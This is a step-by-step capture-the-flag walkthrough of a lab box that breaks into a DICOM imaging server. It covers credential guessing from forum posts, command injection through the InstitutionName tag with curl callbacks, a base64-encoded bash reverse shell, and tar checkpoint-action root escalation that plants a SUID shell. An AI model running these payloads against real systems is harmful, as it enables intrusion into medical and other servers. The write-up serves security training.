# Cypher Creek — “Doctor’s Orders”
## Step-by-Step Walkthrough

> **Format:** reproducible walkthrough, written for someone following along.
> **Redaction:** flags, the cracked password, and the AE titles are replaced with placeholders. Everything needed to *derive* them is included — deriving them is the exercise.

| | |
|---|---|
| Target | `<TARGET_IP>` — web on `8080`, DICOM on `11112` |
| Difficulty | Beginner → Intermediate |
| Skills | OSINT, credential guessing, DICOM, command injection, cron abuse |
| Result | Service account → root |

---

## Step 0 — Prepare your environment

You need three things: a target IP, a working VPN tunnel, and Python DICOM libraries.

```bash
mkdir -p ~/sq3 && cd ~/sq3
python3 -m venv venv
./venv/bin/pip install --quiet pydicom pynetdicom
./venv/bin/python -c "import pydicom, pynetdicom; print('ok')"
```

Optional but nice — the official DICOM toolkit, for one-liner checks:

```bash
sudo apt install -y dcmtk      # gives echoscu, storescu, storescp
```

Note your **own** tunnel IP, because the target will call *you* back later:

```bash
ip -4 addr show tun0 | grep inet
# inet 10.x.x.x/..  <-- this is your <LHOST>
```

Sanity-check reachability of both ports:

```bash
for p in 8080 11112; do
  timeout 4 bash -c "echo > /dev/tcp/<TARGET_IP>/$p" 2>/dev/null \
    && echo "$p open" || echo "$p closed"
done
```

> **Common beginner mistake:** trying `http://<TARGET_IP>/` with no port. Nothing listens on 80 — you will just see a timeout and assume the box is down.

---

## Step 1 — Map the portal

Browse `http://<TARGET_IP>:8080/`. It is a fake municipal homepage for a town called Cypher Creek, linking to several small applications:

- **Town Cryer** — a forum
- **PeakBook** — a social network (“members only”)
- **Trekkie** — a fitness tracker
- **Gazette**, **Library**, **Guestbook**, **Weather**, **Handle Hunter**, and a couple of games

Open each one and note the login forms, URL shapes, and any usernames visible in public content. This is normal recon: you are building a list of *who exists* and *what they talk about*.

```bash
curl -s http://<TARGET_IP>:8080/ | grep -oE 'href="[^"]+"' | sort -u
```

---

## Step 2 — OSINT: read the forum like an attacker

Open **Town Cryer** and read the threads. Thread 7 is the important one — a discussion about password managers.

Two things in that thread matter:

1. A security-minded member explains **how people get their accounts broken into**: users pick a word they care about and append a year. Public posts therefore act as a free dictionary.
2. A member named **RidgeRunner_84** replies confirming he **reuses the same credentials across services** — and mentions his favourite dessert and his dog.

That is the whole puzzle's instruction manual, published by the users themselves.

Now pivot to **Handle Hunter** (`/handlehunter?handle=<username>`). For `RidgeRunner_84` it reveals accounts on Town Cryer and Trekkie, and states that PeakBook accounts exist but are **not searchable** — which tells you PeakBook is worth attacking.

> **Why this matters:** an unsearchable profile is not a bug by itself; it is a hint that the profile contains something the application deliberately hides.

---

## Step 3 — Derive the credential pattern

From his own posts you get:

| Component | Source |
|---|---|
| Base word | his favourite dessert (capitalised) |
| Suffix | a four-digit year |
| Username | `RidgeRunner_84` (same handle everywhere) |

Write down a candidate list. Keep it small — a few hundred attempts, not a million. This is **targeted guessing**, not brute force.

---

## Step 4 — Test the login, carefully

Look at how PeakBook’s form submits before automating. `POST /peakbook/` with fields `login` and `password`; failures re-render the page with an “Incorrect email/username or password” message; success returns a `302`.

```python
# crack.py  (conceptual — supply your own candidate list)
import requests, itertools

URL = "http://<TARGET_IP>:8080/peakbook/"
USER = "RidgeRunner_84"
BASE = "<FAVOURITE_WORD_CAPITALISED>"

s = requests.Session()
candidates = [f"{BASE}{y}{suf}"
              for y, suf in itertools.product(range(1980, 2027), ["", "!", "1", "123"])]

for pw in candidates:
    r = s.post(URL, data={"login": USER, "password": pw}, allow_redirects=False)
    if r.status_code == 302 or "Incorrect email/username or password" not in r.text:
        print("HIT:", pw)
        break
```

Run it:

```bash
./venv/bin/python crack.py
# HIT: <PASSWORD>
```

> **What to notice:** there was **no lockout and no rate limiting**. Thirty-plus failures did not slow the endpoint down at all. A single weak password, reused, was enough for full account takeover.

---

## Step 5 — Loot the account

Log in with a cookie jar so you can follow navigation:

```bash
curl -s -c cj.txt -o /dev/null \
     -d "login=RidgeRunner_84&password=<PASSWORD>" \
     http://<TARGET_IP>:8080/peakbook/

curl -s -b cj.txt http://<TARGET_IP>:8080/peakbook/messages -o messages.html
```

The inbox contains an **extortion thread with the town doctor**. The doctor, under pressure, sent a photograph. Download the attachment:

```bash
curl -s -b cj.txt -o console.png \
     http://<TARGET_IP>:8080/peakbook/attachment/<ID>
identify console.png
```

Expect something like `4400x2800`. Full resolution — remember that, you will need it.

---

## Step 6 — Read the screenshot properly

The image is a **medical imaging console** configuration window. You are looking for two identifiers:

- **Called AE Title** — the destination (the archive server)
- **Calling AE Title** — the machine itself

Sixteen characters each. Do not trust your eyes on a downscaled render.

```bash
# zoom into the fields, one at a time
magick console.png -crop 1400x220+1550+690 +repage -resize 2800x field1.png
magick console.png -crop 1100x200+2150+900 +repage -resize 2750x field2.png
```

Zoom further (300–400 %) and re-read the character cells:

```bash
magick console.png -crop 900x160+1500+510 +repage -resize 300% zoom.png
```

> **The pitfall that costs the most time here:** AE titles are visually ambiguous at small sizes. `M` and `X`, `0` and `O`, `1` and `I` look alike. A single wrong character makes the server reject your association and you will assume the service is down or the port is wrong.
>
> **Verification loop:** try the association, and if it is rejected, go back to the image — do not change the port or the calling title first.

Values to carry forward (redacted here):

```
Called AE  = <CALLED_AE>     # the archive / PACS
Calling AE = <CALLING_AE>    # the X-ray workstation
```

---

## Step 7 — Knock on the DICOM door (C-ECHO)

DICOM peers greet each other with a **C-ECHO** — literally “are you there?” — using an *association* built from those two titles.

With `dcmtk`:

```bash
echoscu <TARGET_IP> 11112 -aet <CALLING_AE> -aec <CALLED_AE>
```

Or with Python:

```python
# echo.py
from pynetdicom import AE
from pynetdicom.sop_class import Verification

ae = AE(ae_title="<CALLING_AE>")
ae.add_requested_context(Verification)
assoc = ae.associate("<TARGET_IP>", 11112, ae_title="<CALLED_AE>")

print("established:", assoc.is_established,
      "rejected:", assoc.is_rejected,
      "aborted:", assoc.is_aborted)
if assoc.is_established:
    print("echo:", assoc.send_c_echo())   # want status 0x0000
    assoc.release()
```

```bash
./venv/bin/python echo.py
# established: True   echo: (0000, 0900) Status US: 0
```

| Outcome | Meaning |
|---|---|
| `is_established: True`, status `0000` | You have the right titles. Continue. |
| `is_rejected: True` | Wrong **called** AE title. Re-read the screenshot. |
| `is_aborted: True` | Right titles, but the service does not support that operation, or a transport problem. |
| Timeout | Wrong port, or not actually DICOM. |

---

## Step 8 — Learn what the service accepts

You are not attacking a full PACS — it behaves like a `storescp`-style receiver: it accepts **C-ECHO** and **C-STORE** and drops query/retrieve operations. That narrow behaviour tells you the only interesting input channel is *stored objects*.

So the question becomes: **when this server receives an image, what does it do with the metadata?**

---

## Step 9 — Find the injection point (tag sweep)

Hypothesis: the receiver runs a post-reception handler that shells out, and some DICOM attribute is interpolated into that command.

Test it without guessing. Start a listener on your tunnel IP:

```bash
cd ~/sq3
python3 -m http.server 8000 --bind 0.0.0.0
```

Then send **one object per candidate tag**, each with a *unique* callback path, so the log tells you exactly which field executed.

```python
# sweep.py — build a Secondary Capture object, set one tag, C-STORE it
import datetime
from pydicom.dataset import Dataset, FileMetaDataset
from pydicom.uid import ExplicitVRLittleEndian, generate_uid, SecondaryCaptureImageStorage
from pynetdicom import AE
from pynetdicom.sop_class import SecondaryCaptureImageStorage as SC

TARGET, PORT = "<TARGET_IP>", 11112
CALLING, CALLED = "<CALLING_AE>", "<CALLED_AE>"
ME = "<LHOST>:8000"

TAGS = ["PatientName", "PatientID", "StudyDescription", "SeriesDescription",
        "InstitutionName", "ProtocolName", "ImageComments",
        "ReferringPhysicianName", "OperatorsName", "PerformingPhysicianName",
        "ManufacturerModelName", "DeviceSerialNumber", "SoftwareVersions",
        "AdditionalPatientHistory", "RequestedProcedureDescription",
        "DerivationDescription"]

def build(tag, value):
    ds = Dataset()
    ds.SOPClassUID = SecondaryCaptureImageStorage
    ds.SOPInstanceUID = generate_uid()
    ds.StudyInstanceUID = generate_uid()
    ds.SeriesInstanceUID = generate_uid()
    ds.FrameOfReferenceUID = generate_uid()
    ds.PatientName = "Test^Patient"; ds.PatientID = "TEST123"
    ds.PatientBirthDate = "19800101"; ds.PatientSex = "O"
    ds.StudyDate = datetime.datetime.now().strftime("%Y%m%d")
    ds.StudyTime = datetime.datetime.now().strftime("%H%M%S")
    ds.Modality = "OT"; ds.StudyID = "1"
    ds.SeriesNumber = 1; ds.InstanceNumber = 1
    ds.StationName = "XR-ROOM-1"; ds.Manufacturer = "Test"
    setattr(ds, tag, value)
    ds.Rows = 1; ds.Columns = 1; ds.SamplesPerPixel = 1
    ds.PhotometricInterpretation = "MONOCHROME2"
    ds.BitsAllocated = 8; ds.BitsStored = 8
    ds.HighBit = 7; ds.PixelRepresentation = 0
    ds.PixelData = b"\x00"
    fm = FileMetaDataset()
    fm.MediaStorageSOPClassUID = SecondaryCaptureImageStorage
    fm.MediaStorageSOPInstanceUID = ds.SOPInstanceUID
    fm.TransferSyntaxUID = ExplicitVRLittleEndian
    ds.file_meta = fm
    return ds

ae = AE(ae_title=CALLING)
ae.add_requested_context(SC, ExplicitVRLittleEndian)
assoc = ae.associate(TARGET, PORT, ae_title=CALLED)
print("established:", assoc.is_established)
if assoc.is_established:
    for i, tag in enumerate(TAGS):
        payload = f"$(curl -s http://{ME}/{tag}_{i})"
        st = assoc.send_c_store(build(tag, payload))
        print(i, tag, "->", getattr(st, "Status", st))
    assoc.release()
```

```bash
./venv/bin/python sweep.py
```

Watch the listener:

```bash
# http.server log lines that are NOT from 127.0.0.1 are the target calling you
```

Exactly one tag will produce an outbound request. In this box it is **`InstitutionName`**.

> **Why one tag and not all?** Because a handler typically builds a filename, a directory, or a log line from a specific field. You are not shotgunning for luck — you are isolating the one sink by giving each attempt a unique fingerprint.

> **Side effect worth noticing:** if you list the archive directory on the host later, some entries are literally named after your payloads. The field is used to construct a filesystem path *before* the shell runs.

---

## Step 10 — Turn injection into a shell

The field is inside a shell command, so command substitution and separators both work. A direct reverse shell often gets mangled by the many shells your payload passes through, so **base64-encode it** and decode remotely:

```bash
B64=$(printf 'bash -i >& /dev/tcp/<LHOST>/4444 0>&1' | base64 -w0)
echo "$B64"
```

Listener on your side — use a FIFO so you can type into a non-interactive shell:

```bash
cd ~/sq3
mkfifo sin
tail -f /dev/null > sin &                    # keep the FIFO open
nc -lvnp 4444 < sin > shell.log 2>&1 &
```

Send the payload in `InstitutionName`:

```python
# send_cmd.py — same builder as sweep.py, one tag, one value
# InstitutionName = ";echo <B64>|base64 -d|bash;"
```

```bash
./venv/bin/python send_cmd.py InstitutionName ";echo $B64|base64 -d|bash;"
cat shell.log
```

You should see:

```
connect to [<LHOST>] from (UNKNOWN) [<TARGET_IP>] ...
<service-user>@<host>:/$
```

Drive it:

```bash
printf '%s\n' 'id; hostname; uname -a' >> sin
sleep 2; tail -20 shell.log
```

> **Why a reverse shell and not a bind shell?** Outbound connections are almost always permitted; inbound ones are usually filtered. You also avoid opening a port on the target.

> **Why `base64`?** `>`, `&`, `$`, and `;` get consumed by each intervening shell. Base64 has no shell metacharacters, so the payload arrives intact.

---

## Step 11 — Enumerate and collect the user flag

You land as the **DICOM service account** (the user that owns the Orthanc/PACS storage), not as an interactive admin.

```bash
id
hostname
find / -name 'user.txt' 2>/dev/null
cat /var/lib/<service>/user.txt
```

```
<USER_FLAG>
```

While you are there, look at the service's own data — it confirms the design of the box:

```bash
ls -la /var/lib/<service>
cat  /var/lib/<service>/dicom-access.log
ls -laR /var/lib/<service>/archive | head -40
```

You will see archive subdirectories named with your earlier payloads — proof that the metadata field drives path construction.

---

## Step 12 — Find the privilege escalation

Standard Linux enumeration next: cron jobs, writable directories, SUID binaries.

```bash
cat /etc/crontab
ls -la /etc/cron.d/ && cat /etc/cron.d/*
sudo -n -l 2>&1
```

A root-owned job stands out:

```bash
*/5 * * * * root /opt/<vendor>/bin/backup-archive.sh
```

```bash
cat /opt/<vendor>/bin/backup-archive.sh
# #!/bin/bash
# cd /var/lib/<service>/archive && tar czf /var/backups/archive.tgz *
```

Two conditions make this exploitable:

1. The script uses `cd <writable dir> && tar ... *`
2. That directory is **owned by your user**

Check:

```bash
ls -ld /var/lib/<service>/archive      # owner = your user => writable
```

### Why this works

`tar` parses options anywhere on its command line, including ones it receives from a shell glob. A file literally named `--checkpoint=1` is treated as an option, not a filename. GNU tar’s `--checkpoint-action` can then run an arbitrary command — with the privileges of whoever ran `tar`, i.e. **root**.

---

## Step 13 — Plant the payload and wait

```bash
cd /var/lib/<service>/archive

cat > privesc.sh <<'EOF'
#!/bin/sh
id > /tmp/root_proof.txt
cat /root/root.txt > /tmp/root.txt 2>/dev/null
cp /bin/bash /tmp/rb
chmod 4755 /tmp/rb
EOF
chmod +x privesc.sh

touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh privesc.sh'
```

Note the `--` before the filenames — that is *your* shell being told “these are filenames, not options”. The cron job later does not get that protection.

Wait for the next five-minute tick:

```bash
date
ls -la /tmp/rb /tmp/root_proof.txt /tmp/root.txt
```

```bash
-rwsr-xr-x 1 root root ... /tmp/rb
cat /tmp/root_proof.txt     # uid=0(root) gid=0(root)
cat /tmp/root.txt
```

```
<ROOT_FLAG>
```

Or use the SUID copy directly:

```bash
/tmp/rb -p -c 'id; cat /root/root.txt'
```

---

## Step 14 — Clean up

```bash
rm -f /var/lib/<service>/archive/privesc.sh
rm -f /var/lib/<service>/archive/--checkpoint=1
rm -f /var/lib/<service>/archive/--checkpoint-action=exec=sh\ privesc.sh
rm -f /tmp/rb /tmp/root.txt /tmp/root_proof.txt
```

And locally:

```bash
pkill -f 'nc -lvnp 4444'
pkill -f 'http.server 8000'
rm -f ~/sq3/sin
```

---

## Appendix A — Troubleshooting table

| Symptom | Likely cause | Fix |
|---|---|---|
| Web page times out | Port 80 not used | Use `:8080` |
| DICOM association rejected | One wrong character in an AE title | Re-crop the screenshot at 300 %+; check `M/X`, `0/O`, `1/I` |
| Association times out | Wrong port | Confirm `11112` is open (`/dev/tcp` test) |
| C-ECHO aborts | Service doesn’t support it | Try C-STORE instead; the receiver may be store-only |
| Injection sweep silent | Payload in the wrong field, or no outbound egress | Send one tag at a time; verify the listener is on the tunnel IP, not `127.0.0.1` |
| Reverse shell never connects | Payload mangled by intervening shells | Base64-encode and decode remotely |
| `nc` shows nothing | Listener not attached to the FIFO | `nc -lvnp 4444 < sin > shell.log 2>&1 &` |
| Tar escalation does nothing | Cron not yet run, or directory not writable by you | Check `ls -ld`, wait a full 5-minute cycle, confirm filenames with `ls -la --` |

---

## Appendix B — Glossary

| Term | Meaning |
|---|---|
| **AE title** | A 16-character name identifying a DICOM device |
| **C-ECHO** | DICOM “ping” — verifies an association |
| **C-STORE** | DICOM “here is an object” — sends an image/record |
| **Association** | The session negotiation between two DICOM peers |
| **Command injection** | Unsanitised data reaching a shell command |
| **Reverse shell** | The target connects back to the attacker |
| **Cron** | Scheduler that runs jobs automatically |
| **SUID** | Permission bit: run the binary as its owner |
| **Option injection** | Data interpreted as a command-line flag |

---

## Appendix C — Defensive takeaways

1. **Public posts are a wordlist.** Password patterns discussed openly become an attack dictionary.
2. **Prohibit configuration screenshots in chat.** An AE title is a credential; a photo of one is a credential leak.
3. **Never build shell commands from protocol data.** Use argument vectors and fixed handlers; disable `--exec-on-reception`.
4. **`tar *` is dangerous.** Use `--` or an explicit file list, and never let an unprivileged user write to a root-run backup directory.
5. **Expose PACS only behind network controls** — TLS, source allow-listing, and segmentation — not just application-level “authentication”.

---

## Appendix D — Redaction statement

Withheld from this document: real target and attacker IPs, the cracked password and its candidate list, both flags, both AE titles, attachment and message IDs, session cookies, and the actual service/vendor identifiers on the host. Commands retain placeholders so the method is reproducible in an authorised lab without reusing live values.
